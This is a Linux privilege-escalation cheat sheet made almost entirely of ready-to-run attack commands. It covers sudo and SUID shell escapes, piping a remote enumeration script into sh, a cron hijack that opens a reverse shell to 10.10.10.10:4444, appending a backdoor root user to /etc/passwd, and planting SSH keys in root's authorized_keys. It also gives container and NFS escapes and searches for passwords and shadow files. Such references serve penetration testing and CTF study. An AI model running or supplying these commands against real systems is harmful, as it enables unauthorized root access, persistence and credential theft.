# Linux Privilege Escalation

## Initial Enumeration

```bash
# Current user
whoami
id
groups

# System info
uname -a
cat /etc/os-release
cat /proc/version

# Environment
env
echo $PATH

# Users
cat /etc/passwd
cat /etc/shadow  # if readable
cat /etc/group

# Sudo permissions
sudo -l

# SUID files
find / -perm -4000 -type f 2>/dev/null

# SGID files
find / -perm -2000 -type f 2>/dev/null

# World-writable files
find / -writable -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null
```

## Automated Enumeration

```bash
# LinPEAS
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# LinEnum
./LinEnum.sh -t

# linux-exploit-suggester
./linux-exploit-suggester.sh

# pspy (process monitoring)
./pspy64
```

## Sudo Exploits

```bash
# Check sudo version
sudo --version

# List sudo permissions
sudo -l

# Common sudo misconfigs
sudo vim -c '!sh'
sudo less /etc/passwd  # then !sh
sudo more /etc/passwd  # then !sh
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find / -exec /bin/sh \;
sudo nmap --interactive  # nmap !sh
sudo python -c 'import os; os.system("/bin/sh")'
sudo perl -e 'exec "/bin/sh";'
sudo ruby -e 'exec "/bin/sh"'
sudo env /bin/sh

# GTFOBins reference: https://gtfobins.github.io/
```

## SUID Binaries

```bash
# Find SUID binaries
find / -perm -u=s -type f 2>/dev/null

# Common exploitable SUID
/usr/bin/pkexec  # CVE-2021-4034 (PwnKit)
/usr/bin/passwd
/usr/bin/sudo

# Custom SUID binary
# Check if it calls other commands without full path
strings /path/to/suid
ltrace /path/to/suid

# Path hijacking
export PATH=/tmp:$PATH
echo '/bin/sh' > /tmp/command
chmod +x /tmp/command
/path/to/suid
```

## Kernel Exploits

```bash
# Check kernel version
uname -r

# Common exploits
# DirtyCow (< 4.8.3)
# DirtyPipe (5.8 - 5.16.11)
# PwnKit (pkexec)

# linux-exploit-suggester
./linux-exploit-suggester.sh

# Compile exploit
gcc -o exploit exploit.c
gcc -pthread -o exploit exploit.c  # for race conditions
```

## Cron Jobs

```bash
# View cron jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
cat /var/spool/cron/crontabs/*

# Watch for processes
pspy64

# Writable cron scripts
find /etc/cron* -writable 2>/dev/null

# Path hijacking in cron
# If cron runs: * * * * * backup.sh
# And PATH includes /home/user
echo '/bin/bash -i >& /dev/tcp/10.10.10.10/4444 0>&1' > /home/user/backup.sh
chmod +x /home/user/backup.sh
```

## Writable /etc/passwd

```bash
# Check if writable
ls -la /etc/passwd

# Generate password hash
openssl passwd -1 -salt xyz password123

# Add root user
echo 'newroot:$1$xyz$VN5zZCEF8GmLQ0sXqEvzr1:0:0:root:/root:/bin/bash' >> /etc/passwd

# Switch to new user
su newroot
```

## SSH Keys

```bash
# Look for private keys
find / -name "id_rsa" 2>/dev/null
find / -name "*.pem" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null

# Check .ssh directories
ls -la /home/*/.ssh/
ls -la /root/.ssh/

# Add your key to authorized_keys (if writable)
echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys
```

## NFS Shares

```bash
# Check NFS exports
showmount -e target
cat /etc/exports

# Mount share
mkdir /tmp/nfs
mount -t nfs target:/share /tmp/nfs

# Root squash bypass
# If no_root_squash is set:
# Create SUID shell on share
cp /bin/bash /tmp/nfs/bash
chmod +s /tmp/nfs/bash
# On target:
/share/bash -p
```

## Capabilities

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null

# Exploitable capabilities
# cap_setuid
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# cap_dac_read_search (read any file)
./tar -cvf shadow.tar /etc/shadow
./tar -xvf shadow.tar

# cap_net_raw (packet capture)
./tcpdump -i any -w capture.pcap
```

## Docker Escape

```bash
# Check if in container
cat /proc/1/cgroup
ls /.dockerenv

# Docker socket mount
ls -la /var/run/docker.sock
docker run -v /:/host -it alpine chroot /host

# Privileged container
mount /dev/sda1 /mnt
cat /mnt/etc/shadow
```

## LXD/LXC Escape

```bash
# If user is in lxd group
lxc image import ./alpine.tar.gz --alias myimage
lxc init myimage mycontainer -c security.privileged=true
lxc config device add mycontainer mydevice disk source=/ path=/mnt/root recursive=true
lxc start mycontainer
lxc exec mycontainer /bin/sh
# Access host at /mnt/root
```

## Password Hunting

```bash
# Config files
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /var/www/ 2>/dev/null
grep -r "pass" /home/ 2>/dev/null

# History files
cat ~/.bash_history
cat ~/.zsh_history
cat /home/*/.bash_history

# Common locations
cat /var/www/html/wp-config.php
cat /var/www/html/config.php
cat ~/.my.cnf
cat /etc/mysql/my.cnf
```

## Quick Wins Checklist

- [ ] `sudo -l` - Check sudo permissions
- [ ] SUID binaries - `find / -perm -4000 2>/dev/null`
- [ ] Writable /etc/passwd
- [ ] Cron jobs running as root
- [ ] Kernel exploits (check version)
- [ ] Docker/LXD group membership
- [ ] Readable SSH keys
- [ ] Cleartext passwords in files
- [ ] NFS no_root_squash

---

*Last updated: 2026-02-09*
